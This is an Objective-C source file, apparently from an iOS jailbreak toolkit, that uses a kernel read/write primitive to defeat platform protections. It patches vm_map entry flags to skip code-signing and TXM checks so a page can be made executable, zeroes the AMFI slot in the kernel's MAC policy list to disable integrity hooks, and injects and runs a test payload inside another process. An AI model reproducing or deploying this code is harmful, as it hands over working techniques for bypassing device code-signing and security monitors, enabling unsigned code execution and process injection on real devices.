#import "TCExecProbe.h"
#import "TCKernel.h"
#import "TCProcess.h"
#import "TCWatcher.h"
#import "duo_milestone.h"

#import <dlfcn.h>
#import <errno.h>
#import <mach/mach.h>
#import <string.h>
#import <sys/mman.h>
#import <unistd.h>

/* mach_vm_protect is a Mach trap stub exported by libsystem_kernel; the
 * SDK's mach/mach_vm.h is marked unsupported on iOS, so declare the ABI. */
extern int mach_vm_protect(uint32_t target_task, uint64_t address,
                           uint64_t size, int set_maximum,
                           int new_protection);
extern int ptrace(int request, int pid, void *addr, int data);

/*
 * xnu-13432 / 24A446 vm_map_entry layout (from the kernel type encodings and
 * the signed lara-f2 profile):
 *   +0x08 links.next (packed/PAC-signed 42-bit heap pointer)
 *   +0x10 vme_start
 *   +0x18 vme_end
 *   +0x38 vm_map_entry flags (u32), verified against 24A446 disassembly
 *   (vm_map_protect @ 0xfffffe000abceba0 and vm_map_entry_cs_associate):
 *          bits  4..6  protection
 *          bits  8..11 max_protection
 *          bit  19     0x00080000 csm_associated
 *          bit  21     0x00200000 vme_resilient_codesign (fault cs_bypass)
 *          bit  23     0x00800000 vme_xnu_user_debug
 *   vm_map header: +0x00 links.next (first entry), +0x28 nentries
 *
 * An anonymous page faulted through an entry with vme_xnu_user_debug set is
 * retyped XNU_USER_DEBUG by the pmap; SPTM allows RX permissions for that
 * frame type. Setting csm_associated makes vm_map_protect skip the TXM
 * debug-region association call. The page can then be made RX and executed.
 */
enum {
    EPEntryNextOffset = 0x08,
    EPEntryStartOffset = 0x10,
    EPEntryEndOffset = 0x18,
    EPEntryFlagsOffset = 0x38,
    EPEntryScanBytes = 0x40,
    EPFlagProtShift = 4,
    EPFlagProtMask = 0x70,
    EPFlagMaxProtShift = 8,
    EPFlagMaxProtMask = 0xf00,
    EPFlagCSMAssociated = 0x00080000,
    EPFlagResilientCodesign = 0x00200000,
    EPFlagXNUUserDebug = 0x00800000,
    EPTaskMapOffset = 0x28,
    EPProcROOffset = 0x18,
    EPProcROTaskOffset = 0x08,
};

/* mov w0, #0x1337; ret */
static const uint8_t kEPPayload[] = {
    0xE0, 0x66, 0x82, 0x52, 0xC0, 0x03, 0x5F, 0xD6,
};

static NSError *EPError(NSInteger code, NSString *message) {
    return [NSError errorWithDomain:@"TweakCore.ExecProbe" code:code
                           userInfo:@{NSLocalizedDescriptionKey:
                               message ?: @"exec probe failed"}];
}

static uint64_t EPNormalizePointer(uint64_t raw) {
    if (!raw) return 0;
    uint64_t c42 = raw & 0x3ffffffffffULL;
    if (c42 & 0x20000000000ULL) c42 |= ~0x3ffffffffffULL;
    if (c42 >= 0xfffffe0000000000ULL && c42 != ~0ULL) return c42;
    uint64_t v = raw & 0x00ffffffffffffffULL;
    if (v & 0x0000800000000000ULL) v |= 0xff00000000000000ULL;
    if (v >= 0xfffff00000000000ULL && v != ~0ULL) return v;
    return c42;
}

static BOOL EPIsKernelPointer(uint64_t value) {
    return value >= 0xfffffe0000000000ULL && value != ~0ULL;
}

static BOOL EPRead(TCKernel *kernel, uint64_t address, void *buffer,
                   size_t size) {
    if ([kernel readAddress:address buffer:buffer size:size]) return YES;
    usleep(5000);
    return [kernel readAddress:address buffer:buffer size:size];
}

static uint64_t EPTaskForProc(TCKernel *kernel, uint64_t proc,
                              BOOL *fromProcROOut) {
    uint64_t procRO = 0, task = 0;
    if (EPRead(kernel, proc + EPProcROOffset, &procRO, sizeof(procRO))) {
        procRO = EPNormalizePointer(procRO);
        if (EPIsKernelPointer(procRO) &&
            EPRead(kernel, procRO + EPProcROTaskOffset, &task,
                   sizeof(task))) {
            task = EPNormalizePointer(task);
            if (EPIsKernelPointer(task)) {
                if (fromProcROOut) *fromProcROOut = YES;
                return task;
            }
        }
    }
    /* Fallback to proc->task offset used by the 24A446 iPad14,6 table. */
    if (EPRead(kernel, proc + 0x768, &task, sizeof(task))) {
        task = EPNormalizePointer(task);
        if (EPIsKernelPointer(task)) {
            if (fromProcROOut) *fromProcROOut = NO;
            return task;
        }
    }
    return 0;
}

static uint64_t EPMapForTask(TCKernel *kernel, uint64_t task) {
    uint64_t mapRaw = 0;
    if (!EPRead(kernel, task + EPTaskMapOffset, &mapRaw, sizeof(mapRaw)))
        return 0;
    uint64_t map = EPNormalizePointer(mapRaw);
    return EPIsKernelPointer(map) ? map : 0;
}

static BOOL EPFindEntry(TCKernel *kernel, uint64_t map, uint64_t va,
                        uint64_t *entryOut, uint32_t *flagsOut,
                        uint32_t *scannedOut) {
    uint64_t starts[2] = {0, 0};
    (void)EPRead(kernel, map + 0x00, &starts[0], sizeof(starts[0]));
    (void)EPRead(kernel, map + 0x08, &starts[1], sizeof(starts[1]));
    uint32_t scanned = 0;
    for (int s = 0; s < 2; ++s) {
        uint64_t entry = EPNormalizePointer(starts[s]);
        for (uint32_t i = 0; i < 20000 && EPIsKernelPointer(entry); ++i) {
            uint8_t raw[EPEntryScanBytes];
            if (!EPRead(kernel, entry, raw, sizeof(raw))) break;
            uint64_t nextRaw = 0, start = 0, end = 0;
            uint32_t flags = 0;
            memcpy(&nextRaw, raw + EPEntryNextOffset, sizeof(nextRaw));
            memcpy(&start, raw + EPEntryStartOffset, sizeof(start));
            memcpy(&end, raw + EPEntryEndOffset, sizeof(end));
            memcpy(&flags, raw + EPEntryFlagsOffset, sizeof(flags));
            scanned++;
            if (start < end && va >= start && va < end) {
                if (entryOut) *entryOut = entry;
                if (flagsOut) *flagsOut = flags;
                if (scannedOut) *scannedOut = scanned;
                return YES;
            }
            uint64_t next = EPNormalizePointer(nextRaw);
            if (!EPIsKernelPointer(next) || next == entry || next == map)
                break;
            entry = next;
        }
    }
    if (scannedOut) *scannedOut = scanned;
    return NO;
}

static BOOL EPPatchEntryFlags(TCKernel *kernel, uint64_t entry,
                              uint32_t *oldFlagsOut, uint32_t *newFlagsOut) {
    uint64_t oldWord = 0;
    if (!EPRead(kernel, entry + EPEntryFlagsOffset, &oldWord,
                sizeof(oldWord)))
        return NO;
    uint32_t oldFlags = (uint32_t)(oldWord & 0xffffffffULL);
    uint32_t newFlags = oldFlags;
    newFlags = (newFlags & ~(uint32_t)EPFlagMaxProtMask) |
        (7u << EPFlagMaxProtShift);          /* max_prot = R|W|X */
    newFlags |= EPFlagCSMAssociated;          /* skip TXM in vm_map_protect */
    newFlags |= EPFlagResilientCodesign;      /* fault_info.cs_bypass = true */
    newFlags |= EPFlagXNUUserDebug;           /* XNU_USER_DEBUG frame type */
    uint64_t newWord = (oldWord & 0xffffffff00000000ULL) |
        (uint64_t)newFlags;
    if (oldFlagsOut) *oldFlagsOut = oldFlags;
    if (newFlagsOut) *newFlagsOut = newFlags;
    if (newWord == oldWord) return YES;
    BOOL ok = NO;
    if (newWord > oldWord) {
        ok = [kernel kmax64:entry + EPEntryFlagsOffset value:newWord];
    } else {
        ok = [kernel write64:entry + EPEntryFlagsOffset value:newWord
                    observed:NO];
    }
    if (!ok) return NO;
    uint64_t verify = 0;
    if (!EPRead(kernel, entry + EPEntryFlagsOffset, &verify, sizeof(verify)))
        return NO;
    return verify == newWord;
}

static NSString *EPDescribeFlags(uint32_t flags) {
    return [NSString stringWithFormat:
        @"flags=0x%08x prot=%u maxprot=%u csm=%u rcs=%u debug=%u",
        flags,
        (unsigned)((flags & EPFlagProtMask) >> EPFlagProtShift),
        (unsigned)((flags & EPFlagMaxProtMask) >> EPFlagMaxProtShift),
        (unsigned)((flags & EPFlagCSMAssociated) != 0),
        (unsigned)((flags & EPFlagResilientCodesign) != 0),
        (unsigned)((flags & EPFlagXNUUserDebug) != 0)];
}

BOOL TCExecProbeSelfTest(NSString **summary, NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) {
        if (error) *error = EPError(1, @"KRW is not ready");
        return NO;
    }
    {
        int ptRet = ptrace(0 /* PT_TRACE_ME */, 0, NULL, 0);
        int ptErrno = errno;
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPDIAG self ptrace(PT_TRACE_ME) ret=%d errno=%d",
            ptRet, ptErrno]);
    }
    TCProcessInfo *selfInfo =
        [TCProcess.shared processForPID:getpid()];
    if (!selfInfo || !selfInfo.procAddress) {
        if (error) *error = EPError(2, @"could not resolve own proc");
        return NO;
    }
    void *page = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANON, -1, 0);
    if (page == MAP_FAILED) {
        if (error) *error = EPError(3, [NSString stringWithFormat:
            @"mmap failed errno=%d", errno]);
        return NO;
    }
    uint64_t va = (uint64_t)(uintptr_t)page;
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF mmap=0x%llx proc=0x%llx",
        (unsigned long long)va,
        (unsigned long long)selfInfo.procAddress]);

    BOOL fromProcRO = NO;
    uint64_t task = EPTaskForProc(kernel, selfInfo.procAddress, &fromProcRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    if (!task || !map) {
        if (error) *error = EPError(4, [NSString stringWithFormat:
            @"task/map unavailable task=0x%llx map=0x%llx",
            (unsigned long long)task, (unsigned long long)map]);
        return NO;
    }
    uint64_t entry = 0;
    uint32_t flags = 0, scanned = 0;
    if (!EPFindEntry(kernel, map, va, &entry, &flags, &scanned)) {
        if (error) *error = EPError(5, [NSString stringWithFormat:
            @"vm_map entry not found va=0x%llx scanned=%u map=0x%llx",
            (unsigned long long)va, scanned, (unsigned long long)map]);
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF found task=0x%llx(via=%@) map=0x%llx entry=0x%llx "
        @"scanned=%u %@",
        (unsigned long long)task, fromProcRO ? @"proc_ro" : @"proc_task",
        (unsigned long long)map, (unsigned long long)entry, scanned,
        EPDescribeFlags(flags)]);

    uint32_t oldFlags = 0, newFlags = 0;
    if (!EPPatchEntryFlags(kernel, entry, &oldFlags, &newFlags)) {
        if (error) *error = EPError(6, @"vm_map entry flag patch failed");
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF patched entry=0x%llx %@ -> %@",
        (unsigned long long)entry,
        EPDescribeFlags(oldFlags), EPDescribeFlags(newFlags)]);

    memcpy(page, kEPPayload, sizeof(kEPPayload));
    kern_return_t kr = mach_vm_protect(mach_task_self(),
        (mach_vm_address_t)va, 0x4000, FALSE,
        VM_PROT_READ | VM_PROT_EXECUTE);
    int mpRet = -999;
    int mpErrno = 0;
    if (kr != KERN_SUCCESS) {
        errno = 0;
        mpRet = mprotect(page, 0x4000, PROT_READ | PROT_EXEC);
        mpErrno = errno;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF protect mach_vm_protect=0x%x mprotect=%d errno=%d",
        (unsigned)kr, mpRet, mpErrno]);
    if (kr != KERN_SUCCESS && mpRet != 0) {
        if (error) *error = EPError(7, [NSString stringWithFormat:
            @"could not make page executable kr=0x%x errno=%d",
            (unsigned)kr, mpErrno]);
        return NO;
    }
    __builtin___clear_cache((char *)page, (char *)page + 0x4000);
    uint32_t (*fn)(void) = (uint32_t (*)(void))((uintptr_t)page);
    uint32_t result = fn();
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE SELF call result=0x%x", result]);
    if (result != 0x1337) {
        if (error) *error = EPError(8, [NSString stringWithFormat:
            @"unexpected payload result 0x%x", result]);
        return NO;
    }
    if (summary) *summary = [NSString stringWithFormat:
        @"va=0x%llx entry=0x%llx scanned=%u result=0x%x",
        (unsigned long long)va, (unsigned long long)entry, scanned,
        result];
    return YES;
}

/* mac_policy_list in the 24A446 kernelcache (__DATA_CONST, read-only late):
 *   +0x00 numloaded, +0x04 max, +0x08 maxindex, +0x0c staticmax,
 *   +0x10 chunks, +0x14 freehint, +0x18 entries (mac_policy_conf **).
 * If more than the 8 static policies are loaded, entries points to a kalloc'd
 * array. Clearing the AMFI slot makes MAC_POLICY_ITERATE skip AMFI entirely
 * (mpc == NULL -> continue), so its proc_check_debug / proc_check_run_cs_invalid
 * / mmap (library validation) hooks disappear. */
static void EPNullAmfiPolicy(TCKernel *kernel) {
    const uint64_t listStatic = 0xfffffe0007e9b0c0ULL;
    const uint64_t dataConstStart = 0xfffffe0007d80000ULL;
    const uint64_t dataConstEnd = 0xfffffe0007ec0000ULL;
    uint64_t slide = kernel.kernelSlide;
    uint64_t list = listStatic + slide;
    uint32_t hdr[6] = {0};
    uint64_t entriesRaw = 0;
    if (!EPRead(kernel, list, hdr, sizeof(hdr)) ||
        !EPRead(kernel, list + 0x18, &entriesRaw, sizeof(entriesRaw))) {
        TCTweakCoreWatcherLog(@"EPMAC read mac_policy_list failed");
        return;
    }
    uint64_t entries = EPNormalizePointer(entriesRaw);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMAC list=0x%llx numloaded=%u max=%u maxindex=%u staticmax=%u chunks=%u freehint=%u entries=0x%llx",
        (unsigned long long)list, hdr[0], hdr[1], hdr[2], hdr[3], hdr[4], hdr[5],
        (unsigned long long)entries]);
    if (!EPIsKernelPointer(entries) || hdr[0] > 64 || hdr[2] > 64) {
        TCTweakCoreWatcherLog(@"EPMAC implausible mac_policy_list; not touching");
        return;
    }
    BOOL entriesRO = (entries >= dataConstStart + slide &&
                      entries < dataConstEnd + slide);
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMAC entries=0x%llx %@", (unsigned long long)entries,
        entriesRO ? @"in-__DATA_CONST(RO)" : @"heap(writable?)"]);
    int amfiIndex = -1;
    for (uint32_t i = 0; i <= hdr[2] && i < 64; ++i) {
        uint64_t mpcRaw = 0;
        if (!EPRead(kernel, entries + (uint64_t)i * 8, &mpcRaw, sizeof(mpcRaw)) ||
            !mpcRaw) {
            continue;
        }
        uint64_t mpc = EPNormalizePointer(mpcRaw);
        if (!EPIsKernelPointer(mpc)) continue;
        uint64_t namePtrRaw = 0;
        char name[48] = {0};
        if (EPRead(kernel, mpc, &namePtrRaw, sizeof(namePtrRaw))) {
            uint64_t namePtr = EPNormalizePointer(namePtrRaw);
            if (EPIsKernelPointer(namePtr)) {
                (void)EPRead(kernel, namePtr, name, sizeof(name) - 1);
            }
        }
        name[sizeof(name) - 1] = '\0';
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPMAC [%u] mpc=0x%llx name=%s", i,
            (unsigned long long)mpc, name[0] ? name : "?"]);
        if (strstr(name, "AppleMobileFileIntegrity") ||
            strstr(name, "AMFI")) {
            amfiIndex = (int)i;
        }
    }
    if (amfiIndex < 0) {
        TCTweakCoreWatcherLog(@"EPMAC AMFI policy not found");
        return;
    }
    if (entriesRO) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPMAC AMFI at [%d] but entries array is read-only; skip", amfiIndex]);
        return;
    }
    uint64_t slot = entries + (uint64_t)amfiIndex * 8;
    BOOL zeroed = [kernel zero64:slot];
    uint64_t verify = 1;
    BOOL readOK = EPRead(kernel, slot, &verify, sizeof(verify));
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"EPMAC AMFI slot=0x%llx zero64=%d verify_ok=%d verify=0x%llx",
        (unsigned long long)slot, zeroed, readOK,
        (unsigned long long)verify]);
}

BOOL TCExecProbeRemote(uint64_t targetProcAddress, NSString **summary,
                       NSError **error) {
    TCKernel *kernel = TCKernel.shared;
    if (!kernel.ready) {
        if (error) *error = EPError(20, @"KRW is not ready");
        return NO;
    }
    BOOL fromProcRO = NO;
    uint64_t task = EPTaskForProc(kernel, targetProcAddress, &fromProcRO);
    uint64_t map = task ? EPMapForTask(kernel, task) : 0;
    if (!task || !map) {
        if (error) *error = EPError(21, [NSString stringWithFormat:
            @"target task/map unavailable task=0x%llx map=0x%llx",
            (unsigned long long)task, (unsigned long long)map]);
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE proc=0x%llx task=0x%llx(via=%@) map=0x%llx",
        (unsigned long long)targetProcAddress, (unsigned long long)task,
        fromProcRO ? @"proc_ro" : @"proc_task", (unsigned long long)map]);

    uint64_t mmapArgs[8] = {0, 0x4000, PROT_READ | PROT_WRITE,
        MAP_PRIVATE | MAP_ANON, (uint64_t)-1, 0, 0, 0};
    uint64_t va = 0;
    NSError *callError = nil;
    if (!krw_duo_general_call_name("mmap", mmapArgs, &va, &callError)) {
        if (error) *error = callError ?: EPError(22, @"target mmap failed");
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE mmap=0x%llx", (unsigned long long)va]);
    if (!va || va == ~0ULL) {
        if (error) *error = EPError(23, [NSString stringWithFormat:
            @"target mmap returned 0x%llx", (unsigned long long)va]);
        return NO;
    }

    uint64_t entry = 0;
    uint32_t flags = 0, scanned = 0;
    if (!EPFindEntry(kernel, map, va, &entry, &flags, &scanned)) {
        if (error) *error = EPError(24, [NSString stringWithFormat:
            @"target vm_map entry not found va=0x%llx scanned=%u",
            (unsigned long long)va, scanned]);
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE found entry=0x%llx scanned=%u %@",
        (unsigned long long)entry, scanned, EPDescribeFlags(flags)]);

    /* Read-only diagnostics (diag build: no writes, no target faults). */
    {
        uint64_t slide = kernel.kernelSlide;
        uint64_t pmapRaw = 0, txmRaw = 0, txmWord = 0;
        uint64_t pmap = 0, txm = 0;
        if (EPRead(kernel, map + 0x58, &pmapRaw, sizeof(pmapRaw))) {
            pmap = EPNormalizePointer(pmapRaw);
        }
        if (pmap && EPRead(kernel, pmap + 0x88, &txmRaw, sizeof(txmRaw))) {
            txm = EPNormalizePointer(txmRaw);
        }
        if (txm) {
            (void)EPRead(kernel, txm + 0x30, &txmWord, sizeof(txmWord));
        }
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"EPDIAG slide=0x%llx map=0x%llx pmapRaw=0x%llx pmap=0x%llx txmRaw=0x%llx txm=0x%llx word30=0x%llx",
            (unsigned long long)slide, (unsigned long long)map,
            (unsigned long long)pmapRaw, (unsigned long long)pmap,
            (unsigned long long)txmRaw, (unsigned long long)txm,
            (unsigned long long)txmWord]);

        uint64_t prRaw = 0;
        if (EPRead(kernel, targetProcAddress + 0x18, &prRaw, sizeof(prRaw))) {
            uint64_t pr = EPNormalizePointer(prRaw);
            uint64_t f78 = 0;
            if (EPIsKernelPointer(pr)) {
                (void)EPRead(kernel, pr + 0x78, &f78, sizeof(f78));
            }
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPDIAG target procRoRaw=0x%llx procRo=0x%llx [0x78]=0x%llx",
                (unsigned long long)prRaw, (unsigned long long)pr,
                (unsigned long long)f78]);
        }
        TCProcessInfo *selfInfo =
            [TCProcess.shared processForPID:getpid()];
        if (selfInfo && selfInfo.procAddress) {
            uint64_t selfPrRaw = 0, selfPr = 0, selfF78 = 0;
            if (EPRead(kernel, selfInfo.procAddress + 0x18, &selfPrRaw,
                       sizeof(selfPrRaw))) {
                selfPr = EPNormalizePointer(selfPrRaw);
                if (EPIsKernelPointer(selfPr)) {
                    (void)EPRead(kernel, selfPr + 0x78, &selfF78,
                                 sizeof(selfF78));
                }
            }
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPDIAG self proc=0x%llx procRoRaw=0x%llx procRo=0x%llx [0x78]=0x%llx",
                (unsigned long long)selfInfo.procAddress,
                (unsigned long long)selfPrRaw, (unsigned long long)selfPr,
                (unsigned long long)selfF78]);
        }
        const uint64_t gotSlots[] = {
            0xfffffe00080dc520ULL, 0xfffffe00080dc528ULL,
            0xfffffe00080dc5a0ULL, 0xfffffe00080dc890ULL,
        };
        for (int i = 0; i < 4; ++i) {
            uint64_t v = 0;
            BOOL ok = EPRead(kernel, gotSlots[i] + slide, &v, sizeof(v));
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"EPDIAG got[%d] slot=0x%llx ok=%d val=0x%016llx", i,
                (unsigned long long)(gotSlots[i] + slide), ok,
                (unsigned long long)v]);
        }
    }
    if (error) *error = EPError(90, @"diagnostic-only build");
    return NO;

    /* Fault the page in as a plain anonymous RW page first. */
    callError = nil;
    if (!krw_duo_general_write(va, kEPPayload, sizeof(kEPPayload),
                               &callError)) {
        if (error) *error = callError ?: EPError(26, @"target payload write failed");
        return NO;
    }
    uint8_t readback[8] = {0};
    NSError *rbError = nil;
    BOOL rbOK = krw_duo_general_read(va, readback, sizeof(readback), &rbError);
    uint64_t rbBytes = 0;
    memcpy(&rbBytes, readback, sizeof(rbBytes));
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE payload written 0x%016llx readback_ok=%d bytes=0x%016llx",
        (unsigned long long)va, rbOK, (unsigned long long)rbBytes]);

    /* Prefer the Mach trap (no MAC mprotect hook). Fall back to mprotect. */
    kern_return_t kr = KERN_FAILURE;
    BOOL haveMachResult = NO;
    uint64_t taskPort = 0;
    BOOL haveTaskPort = NO;
    uint64_t selfSymAddr = (uint64_t)(uintptr_t)
        dlsym(RTLD_DEFAULT, "mach_task_self_");
    if (selfSymAddr) {
        NSError *readError = nil;
        if (krw_duo_general_read(selfSymAddr, &taskPort, sizeof(uint32_t),
                                 &readError) && taskPort) {
            haveTaskPort = YES;
        } else {
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE REMOTE mach_task_self_ read failed port=%llu err=%@",
                (unsigned long long)taskPort,
                readError.localizedDescription ?: @"unknown"]);
        }
    } else {
        TCTweakCoreWatcherLog(@"TCVMPROBE REMOTE mach_task_self_ unavailable");
    }
    if (haveTaskPort) {
        uint64_t vmArgs[8] = {taskPort, va, 0x4000, 0 /*set_max*/,
            VM_PROT_READ | VM_PROT_EXECUTE, 0, 0, 0};
        uint64_t vmRet = 0;
        NSError *vmError = nil;
        if (krw_duo_general_call_name("mach_vm_protect", vmArgs, &vmRet,
                                      &vmError)) {
            kr = (kern_return_t)(int32_t)(uint32_t)vmRet;
            haveMachResult = YES;
        } else {
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE REMOTE mach_vm_protect call failed: %@",
                vmError.localizedDescription ?: @"unknown"]);
        }
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE mach_vm_protect ok=%d kr=0x%x",
        haveMachResult, (unsigned)kr]);
    uint64_t postWord = 0;
    if (EPRead(kernel, entry + EPEntryFlagsOffset, &postWord,
               sizeof(postWord))) {
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE post-protect entry=0x%llx %@",
            (unsigned long long)entry,
            EPDescribeFlags((uint32_t)(postWord & 0xffffffffULL))]);
    }
    uint32_t postFlags = (uint32_t)(postWord & 0xffffffffULL);
    BOOL associated = (postFlags & EPFlagCSMAssociated) &&
        (postFlags & EPFlagXNUUserDebug) &&
        ((postFlags & EPFlagProtMask) >> EPFlagProtShift) ==
            (VM_PROT_READ | VM_PROT_EXECUTE);
    if (!associated) {
        /* Fallback: the monitor refused the debug region. Patch the entry
         * flags directly and protect again (csm_associated skips TXM). */
        uint32_t oldFlags = 0, newFlags = 0;
        if (!EPPatchEntryFlags(kernel, entry, &oldFlags, &newFlags)) {
            if (error) *error = EPError(25, @"target vm_map flag patch failed");
            return NO;
        }
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE patched entry=0x%llx %@ -> %@",
            (unsigned long long)entry,
            EPDescribeFlags(oldFlags), EPDescribeFlags(newFlags)]);
        if (haveTaskPort) {
            uint64_t vmArgs[8] = {taskPort, va, 0x4000, 0,
                VM_PROT_READ | VM_PROT_EXECUTE, 0, 0, 0};
            uint64_t vmRet = 0;
            NSError *vmError = nil;
            if (krw_duo_general_call_name("mach_vm_protect", vmArgs, &vmRet,
                                          &vmError)) {
                kr = (kern_return_t)(int32_t)(uint32_t)vmRet;
                haveMachResult = YES;
            }
            TCTweakCoreWatcherLog([NSString stringWithFormat:
                @"TCVMPROBE REMOTE mach_vm_protect retry ok=%d kr=0x%x",
                haveMachResult, (unsigned)kr]);
            postWord = 0;
            if (EPRead(kernel, entry + EPEntryFlagsOffset, &postWord,
                       sizeof(postWord))) {
                TCTweakCoreWatcherLog([NSString stringWithFormat:
                    @"TCVMPROBE REMOTE post-protect2 entry=0x%llx %@",
                    (unsigned long long)entry,
                    EPDescribeFlags((uint32_t)(postWord & 0xffffffffULL))]);
            }
        }
    }
    if (!haveMachResult || kr != KERN_SUCCESS) {
        uint64_t mpArgs[8] = {va, 0x4000,
            VM_PROT_READ | VM_PROT_EXECUTE, 0, 0, 0, 0, 0};
        uint64_t mpRet = 0;
        NSError *mpError = nil;
        BOOL mpOK = krw_duo_general_call_name("mprotect", mpArgs, &mpRet,
                                              &mpError);
        TCTweakCoreWatcherLog([NSString stringWithFormat:
            @"TCVMPROBE REMOTE mprotect ok=%d ret=0x%llx err=%@",
            mpOK, (unsigned long long)mpRet,
            mpError.localizedDescription ?: @"none"]);
        if (!mpOK || (uint32_t)mpRet != 0) {
            if (error) *error = EPError(27, [NSString stringWithFormat:
                @"could not make target page executable kr=0x%x mret=0x%llx",
                (unsigned)kr, (unsigned long long)mpRet]);
            return NO;
        }
    }

    uint64_t result = 0;
    callError = nil;
    if (!krw_duo_general_call_address(va, NULL, &result, &callError)) {
        if (error) *error = callError ?: EPError(28, @"target payload call failed");
        return NO;
    }
    TCTweakCoreWatcherLog([NSString stringWithFormat:
        @"TCVMPROBE REMOTE call result=0x%llx",
        (unsigned long long)result]);
    if ((uint32_t)result != 0x1337) {
        if (error) *error = EPError(29, [NSString stringWithFormat:
            @"unexpected target payload result 0x%llx",
            (unsigned long long)result]);
        return NO;
    }
    if (summary) *summary = [NSString stringWithFormat:
        @"va=0x%llx entry=0x%llx scanned=%u result=0x%llx",
        (unsigned long long)va, (unsigned long long)entry, scanned,
        (unsigned long long)result];
    return YES;
}
